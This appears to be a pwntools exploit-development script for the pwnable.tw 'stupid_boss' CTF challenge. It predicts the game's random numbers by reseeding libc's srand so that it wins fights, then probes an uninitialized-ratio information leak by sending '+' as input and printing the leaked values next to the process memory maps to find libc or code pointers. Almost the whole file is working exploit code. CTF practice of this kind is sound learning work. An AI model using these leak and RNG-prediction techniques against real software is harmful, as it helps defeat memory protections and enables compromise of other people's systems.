#!/usr/bin/env python3
# Probe several uninitialized-ratio leak timings to find one that yields a code/libc pointer.
import re, time, sys, traceback
from pwn import *
from ctypes import CDLL

context.arch = 'amd64'
context.log_level = 'info'
context.timeout = 15

BASE = 0x44444444
INC = 4444
libc_c = CDLL('libc.so.6')

RUN = '/home/folly/ctf/pwnable.tw/stupid_boss/run'
LIBS = f'.:{RUN}/root/usr/lib/x86_64-linux-gnu:{RUN}/root/lib/x86_64-linux-gnu'

skills = {'ASM': 0, 'C': 0, 'Ruby': 0, 'Java': 0, 'Python': 0, 'Javascript': 0}
minions = 0
created = {'trojan': False, 'web': False}
p = process([f'{RUN}/ld-2.23.so', '--library-path', LIBS, f'{RUN}/stupid'], cwd=RUN)

def ru(marker, t=15, tag=''):
    data = p.recvuntil(marker, timeout=t)
    if isinstance(marker, (tuple, list)):
        ok = any(m in data for m in marker)
    else:
        ok = marker in data
    if not ok:
        raise RuntimeError(f'recvuntil {marker!r} timed out ({tag}); got {data[-300:]!r}')
    if b'Invalid choice' in data:
        raise RuntimeError(f'menu spam during {tag}: {data[-300:]!r}')
    return data

def sd(data, tag=''):
    log.info('SD %r (%s)', data, tag)
    p.sendline(data)

def pred_minion(n):
    libc_c.srand(BASE + INC * n)
    return [libc_c.rand() % 5 for _ in range(5)]

def pred_king(t):
    libc_c.srand(t)
    return libc_c.rand() % 5

def fight():
    global minions
    buf = ru(b'Please enter number 1 :', tag='fight-start')
    is_minion = b'King of the' not in buf
    if is_minion:
        minions += 1
        nums = pred_minion(minions)
    for i in range(5):
        if i > 0:
            ru(f'Please enter number {i+1} :'.encode(), tag=f'round{i+1}')
        if is_minion:
            sd(str((nums[i] + 1) % 5).encode())
        else:
            now = time.time(); t = int(now); frac = now - t
            pref = t + 1 if frac > 0.7 else t
            sd(str((pred_king(pref) + 1) % 5).encode())

def handle_creation(kind):
    log.info('BOSS CREATION: %s', kind)
    if kind == 'trojan':
        ru(b'Your choice: ', tag='trojan slot1'); sd(b'2')      # C
        ru(b'Ratio: ', tag='trojan ratio1'); sd(b'+')           # LEAK in create frame
        ru(b'Your choice: ', tag='C std'); sd(b'1')
        ru(b'Your choice: ', tag='trojan slot2'); sd(b'1')      # ASM
        ru(b'Ratio: ', tag='trojan ratio2'); sd(b'100')
        ru(b'architecture of the ASM: ', tag='arch'); sd(b'x86')
    else:
        ru(b'Your choice: ', tag='web slot1'); sd(b'1')         # Ruby
        ru(b'Ratio: ', tag='web ratio1'); sd(b'+')              # LEAK in create frame
        ru(b'version number: ', tag='ruby ver'); sd(b'2.0')
        ru(b'Your choice: ', tag='web slot2'); sd(b'2')         # Java
        ru(b'Ratio: ', tag='web ratio2'); sd(b'100')
        ru(b'version number: ', tag='java ver'); sd(b'2.0')
    created[kind] = True

def after_fight():
    buf = ru((b'* 1. Check status', b'Here comes the stupid bosses'), tag='after-fight')
    for amt, lang in re.findall(rb'You gain (\d+) (\w+) exp', buf):
        skills[lang.decode()] += int(amt)
    if b'Here comes the stupid bosses' in buf:
        line = p.recvline(timeout=5)
        if b'trojan' in line: kind = 'trojan'
        elif b'website' in line: kind = 'web'
        else: raise RuntimeError(f'unknown boss kind: {line!r}')
        handle_creation(kind)
    ru(b'Your choice: ', tag='main-menu')

def show(letter):
    sd(b'3', tag='manage'); ru(b'<w/t/m> : '); sd(letter)
    ru(b'Your choice: ', tag='proj menu'); sd(b'1', tag='show info')
    out = ru(b'1. Show project language details', tag='info out')
    ru(b'Your choice: ', tag='proj menu2'); sd(b'3', tag='back')
    ru(b'Your choice: ', tag='main menu')
    return [int(x) for x in re.findall(rb'Ratio: (\d+) %', out)]

def change_leak(letter, c1, c2, h1, h2):
    sd(b'3', tag='manage'); ru(b'<w/t/m> : '); sd(letter)
    ru(b'Your choice: ', tag='proj menu'); sd(b'2', tag='change')
    ru(b'Your choice: ', tag='slot1'); sd(c1)
    ru(b'Ratio: ', tag='slot1 ratio'); sd(b'+')
    h1()
    ru(b'Your choice: ', tag='slot2'); sd(c2)
    ru(b'Ratio: ', tag='slot2 ratio'); sd(b'+')
    h2()
    ru(b'Your choice: ', tag='proj menu2'); sd(b'1', tag='show info')
    out = ru(b'1. Show project language details', tag='info out')
    ru(b'Your choice: ', tag='proj menu3'); sd(b'3', tag='back')
    ru(b'Your choice: ', tag='main menu')
    return [int(x) for x in re.findall(rb'Ratio: (\d+) %', out)]

def h_cstd():
    ru(b'Your choice: ', tag='C std'); sd(b'1')

def h_arch():
    ru(b'architecture of the ASM: ', tag='arch'); sd(b'x86')

def h_ver():
    ru(b'version number: ', tag='ver'); sd(b'2.0')

def main():
    global minions
    ru(b'Your choice: ', tag='first menu')
    while not (created['trojan'] and created['web']):
        if minions > 80: raise RuntimeError('grind cap')
        sd(b'2', tag='fight'); fight(); after_fight()
        log.info('skills=%s minions=%d', skills, minions)
    log.info('BOTH CREATED')
    print('MAPS-AT-START:')
    for line in open(f'/proc/{p.pid}/maps'):
        if 'stupid' in line or 'libc.so.6' in line or '[heap]' in line or '[stack]' in line:
            print('   ', line.rstrip())

    r = show(b't'); print('AFTER-CREATE trojan ratios:', [hex(x) for x in r])
    r = show(b'w'); print('AFTER-CREATE web ratios:', [hex(x) for x in r])
    for trial in range(3):
        r = change_leak(b't', b'2', b'1', h_cstd, h_arch)
        print(f'TRIAL{trial} trojan change ratios:', [hex(x) for x in r])
    for trial in range(3):
        r = change_leak(b'w', b'1', b'2', h_ver, h_ver)
        print(f'TRIAL{trial} web change ratios:', [hex(x) for x in r])

try:
    main()
except Exception:
    traceback.print_exc(); raise
finally:
    p.close()
